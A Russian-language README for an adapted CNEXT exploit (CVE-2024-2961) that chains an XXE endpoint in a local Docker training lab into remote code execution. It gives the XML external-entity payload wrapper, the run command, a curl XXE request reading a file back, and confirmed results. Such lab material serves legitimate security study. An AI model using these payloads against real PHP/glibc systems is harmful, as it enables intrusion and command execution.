# CNEXT — RCE через XXE (CVE-2024-2961)

Адаптированный эксплойт **CNEXT** (Charles FOL / Ambionics) для RCE через уязвимый
XXE-эндпоинт лабы `vulnerable-xxe-app` (`process.php`).

## Что это

CNEXT превращает **произвольное чтение файлов** в PHP (`php://filter`) в **RCE**,
используя переполнение буфера в `iconv()` glibc при конвертации в
`ISO-2022-CN-EXT` (CVE-2024-2961). Требует PHP **< 8.3.7** и уязвимый glibc.

## Что изменено относительно оригинала

Четыре правки под наш XXE-сервис (все отмечены комментариями в коде):

1. **`Remote.send()`** — пейлоад оборачивается в XML-документ, где внешняя
   сущность ссылается на нужный `php://filter`-путь:

   ```python
   xml_data = f"""<?xml version="1.0" encoding="UTF-8"?>
       <!DOCTYPE foo [<!ENTITY s SYSTEM "{path}">]>
       <root><message>&s;</message></root>"""
   return self.session.post(self.url, data=xml_data, headers={"Content-Type": "application/xml"})
   ```

2. **`Remote.download()`** — парсится префикс ответа `Your message has been delivered: `.

3. **`filters`** — разделитель фильтров `|` → `/`
   (`filters = "/".join(filters)`), т.к. путь вставляется в XML SYSTEM entity.

4. **`LIBC_FILE` + `download_file()`** — кроссплатформенный временный путь
   (`tempfile.gettempdir()`) и запись через `open(..., "wb")` вместо POSIX-пути
   `/dev/shm` и `Path.write()` (не работает на Windows).

## Что нужно для запуска

### 1. Зависимости

```bash
pip install ten pwntools
```

Эксплойт использует только чистый Python из `pwntools` (`p64`, `ELF`) и HTTP через
`requests`, поэтому работает **и на Windows, и на Linux/WSL**.

### 2. Поднять лабу (на хосте)

```bash
cd xxe
docker compose up -d --build     # слушает :8090 -> 80
```

### 3. Запуск эксплойта

```bash
python3 cnext-exploit.py \
  -s 5 \
  http://127.0.0.1:8090/process.php \
  "id > /tmp/pwned.txt; hostname >> /tmp/pwned.txt"
```

- `-s 5` — сколько секунд спать перед командой (для достоверной проверки успеха).
- Аргумент-команда ограничена `0x140` байт.

### 4. Проверка RCE

```bash
# читаем записанный файл обратно через XXE
curl -X POST -H "Content-Type: application/xml" \
  --data-binary '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY s SYSTEM "file:///tmp/pwned.txt">]><root><message>&s;</message></root>' \
  http://127.0.0.1:8090/process.php
```

Ожидаемый результат:

```
Your message has been delivered: uid=33(www-data) gid=33(www-data) groups=33(www-data)
<hostname-контейнера>
```

## Проверенные параметры окружения

| Параметр | Значение | Статус |
|----------|----------|--------|
| PHP | 7.4.33 | ✓ (< 8.3.7) |
| glibc | 2.31 (Debian bullseye) | ✓ (уязвима к CVE-2024-2961) |
| `zlib`, `iconv`, `filter` | включены | ✓ |
| `allow_url_fopen` | On | ✓ (`data://` работает) |
| Результат | RCE подтверждён (`uid=33(www-data)`) | ✅ |

## Файлы

- `cnext-exploit.py` — адаптированный эксплойт
- `run_exploit.sh` — скрипт запуска (WSL)
- `setup_deps.sh` — установка зависимостей в venv
